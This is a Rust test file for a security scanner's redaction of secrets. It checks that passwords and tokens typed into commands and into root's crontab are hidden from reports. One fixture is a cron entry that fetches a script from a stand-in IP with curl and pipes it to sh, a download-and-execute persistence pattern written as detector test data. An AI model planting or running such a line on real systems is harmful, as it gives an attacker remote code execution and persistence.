//! No secret value reaches a report: what is typed into a command line, a crontab or a variable is
//! hidden, and what is judged is the text before it was hidden.

use scanner::config::Config;
use scanner::modules::secrets::hide_command_secrets;
use scanner::{run_scan, ModuleId, ScanOptions, SysRoot};
use std::fs;
use std::path::Path;

#[test]
fn every_way_a_secret_is_typed_is_hidden() {
    for command in [
        "tool --password  Zq9secret",
        "tool --password\tZq9secret",
        "tool --password 'first Zq9secret'",
        "tool --password=\"first Zq9secret\"",
        "PASSWORD='first Zq9secret' tool",
        "mysql -pZq9secret db",
        "/usr/bin/mysqldump -u root -pZq9secret db",
        "sshpass -p Zq9secret ssh host",
        "sshpass -pZq9secret ssh host",
        "curl -uanv:Zq9secret http://host/",
        "curl -sSuanv:Zq9secret http://host/",
        "curl --user=anv:Zq9secret http://host/",
        "curl -H 'X-Api-Key: Zq9secret' http://host/",
        "curl -H X-Api-Key:Zq9secret http://host/",
        "curl -H \"Authorization: Bearer Zq9secret\" http://host/",
        "curl -H \"Authorization: token Zq9secret\" http://host/",
        "curl -d '{\"user\":\"a\",\"password\":\"Zq9secret\"}' http://host/",
        "curl -d \"{\\\"api_key\\\": \\\"Zq9secret\\\"}\" http://host/",
        "sh -c 'mysql -pZq9secret db'",
        "cmdline=\"mysql -pZq9secret db\"",
        "wget https://anv:Zq9secret@host/x",
    ] {
        let shown = hide_command_secrets(command);
        assert!(!shown.contains("Zq9secret"), "{command} -> {shown}");
        assert_eq!(hide_command_secrets(&shown), shown, "hidden once is hidden: {command}");
    }
}

#[test]
fn what_is_no_secret_stays_as_it_is() {
    for text in [
        "ssh -p 2222 host",
        "mysql -p db",
        "SSH_ASKPASS=/tmp/x ssh host",
        "tool --password-file /etc/x",
        "Account without password: bob",
        "password [success=1 default=ignore] pam_unix.so obscure",
        "the user's token: none",
        "mkdir -p /var/lib/x && sshpass -V",
    ] {
        assert_eq!(hide_command_secrets(text), text);
    }
}

fn write(root: &Path, abs: &str, content: &str) {
    let p = root.join(abs.trim_start_matches('/'));
    fs::create_dir_all(p.parent().expect("parent")).expect("mkdir");
    fs::write(p, content).expect("write");
}

fn scan(crontab: &str) -> scanner::report::Report {
    let dir = tempfile::tempdir().expect("tempdir");
    write(dir.path(), "/etc/passwd", "root:x:0:0:root:/root:/bin/bash\n");
    write(dir.path(), "/etc/machine-id", "0123456789abcdef0123456789abcdef\n");
    write(dir.path(), "/var/spool/cron/crontabs/root", crontab);
    let opts = ScanOptions { modules: vec![ModuleId::Persistence], ..ScanOptions::default() };
    run_scan(&SysRoot::new(dir.path()), &Config::default(), &opts, &|_| {})
}

#[test]
fn a_password_in_roots_crontab_is_nowhere_in_the_report() {
    let line = |password: &str| format!("*/5 * * * * curl -uadmin:{password} http://203.0.113.5/x | sh\n");
    let report = scan(&line("Zq9secret"));
    assert!(report.findings.iter().any(|f| f.evidence.contains("<hidden>")), "{:#?}", report.findings);
    let json = serde_json::to_string(&report).expect("json");
    assert!(!json.contains("Zq9secret"), "{json}");
    // two commands are two subjects, and the same command reads the same in the next scan
    let subjects = |r: &scanner::report::Report| -> Vec<String> {
        r.findings.iter().flat_map(|f| f.subjects.clone()).filter(|s| s.contains("<hidden>")).collect()
    };
    assert!(!subjects(&report).is_empty());
    assert_eq!(subjects(&report), subjects(&scan(&line("Zq9secret"))));
    assert_ne!(subjects(&report), subjects(&scan(&line("another1"))));
}
